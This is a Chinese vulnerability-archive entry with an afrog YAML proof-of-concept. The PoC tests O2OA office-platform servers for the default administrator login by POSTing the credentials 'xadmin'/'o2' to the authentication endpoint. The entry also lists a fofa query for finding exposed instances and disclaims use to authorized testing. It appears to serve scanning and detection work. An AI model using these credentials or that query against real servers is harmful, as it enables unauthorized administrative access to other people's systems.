---
title: 'o2-default-password: O2OA 后台默认密码'
cve: ''
severity: 高危
type: ''
vendor: zoneland
product: O2OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/o2-default-password.yaml
biupoc_url: https://poc.biu.life/ti/VFByADZu-SabUO1AG2soqzgAv-y1UKC9UI8WVoLIxuiHDrnNwa8PX24JsITbu_izLShsDgaoI6LcN6Cl_HbK1cDJYD2Q
references:
- https://www.o2oa.net/cms/serverdeployment/227.html
- https://o2oa.gitbook.io/course/ping-tai-shi-shi/zu-zhi-guan-li/mi-ma-guan-li/guan-li-yuan-mi-ma-guan-li
- https://www.o2oa.net/cms/serverdeployment/230.html
- https://zhuanlan.zhihu.com/p/45570767
- https://forum.o2oa.net/forum.php?mod=viewthread&tid=46
- https://tools.sbbbb.cn/defaultpasswd/
- https://juejin.cn/post/6844904067630645261
- https://github.com/qingchenhh/dicer/blob/main/%E5%B8%B8%E8%A7%81%E7%9A%84%E7%B3%BB%E7%BB%9F(%E8%AE%BE%E5%A4%87)%E9%BB%98%E8%AE%A4%E5%8F%A3%E4%BB%A4%E6%94%B6%E9%9B%86.md
---

# o2-default-password: O2OA 后台默认密码

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VFByADZu-SabUO1AG2soqzgAv-y1UKC9UI8WVoLIxuiHDrnNwa8PX24JsITbu_izLShsDgaoI6LcN6Cl_HbK1cDJYD2Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：O2OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

O2OA是一款开源免费的企业及团队办公平台，提供门户管理、流程管理、信息管理、数据管理四大平台,集工作汇报、项目协作、移动OA、文档分享、流程审批、数据协作等众多功能，满足企业各类管理和协作需求。fofa: title=="O2OA"

## PoC

```yaml
id: o2-default-password

info:
  name: O2OA 后台默认密码
  author: zan8in
  severity: high
  description: |-
    O2OA是一款开源免费的企业及团队办公平台，提供门户管理、流程管理、信息管理、数据管理四大平台,集工作汇报、项目协作、移动OA、文档分享、流程审批、数据协作等众多功能，满足企业各类管理和协作需求。
    fofa: title=="O2OA"
  tags: o2,default-password
  created: 2024/06/25

rules:
  r0:
    request:
      method: POST
      path: /x_organization_assemble_authentication/jaxrs/authentication/captcha?v=7.1&l7u46why
      headers:
        Authorization: anonymous
        Content-Type: application/json; charset=UTF-8
      body: |
        {"credential":"xadmin","password":"o2"}
    expression: response.status == 200 && response.body.bcontains(b'"type":') && response.body.bcontains(b'"success"')
expression: r0()
```

独立文件：[`pocs/2025/2025_o2-default-password-o2oa-后台默认密码.yaml`](../../pocs/2025/2025_o2-default-password-o2oa-后台默认密码.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/o2-default-password.yaml
- https://www.o2oa.net/cms/serverdeployment/227.html
- https://o2oa.gitbook.io/course/ping-tai-shi-shi/zu-zhi-guan-li/mi-ma-guan-li/guan-li-yuan-mi-ma-guan-li
- https://www.o2oa.net/cms/serverdeployment/230.html
- https://zhuanlan.zhihu.com/p/45570767
- https://forum.o2oa.net/forum.php?mod=viewthread&tid=46
- https://tools.sbbbb.cn/defaultpasswd/
- https://juejin.cn/post/6844904067630645261
- https://github.com/qingchenhh/dicer/blob/main/%E5%B8%B8%E8%A7%81%E7%9A%84%E7%B3%BB%E7%BB%9F(%E8%AE%BE%E5%A4%87)%E9%BB%98%E8%AE%A4%E5%8F%A3%E4%BB%A4%E6%94%B6%E9%9B%86.md
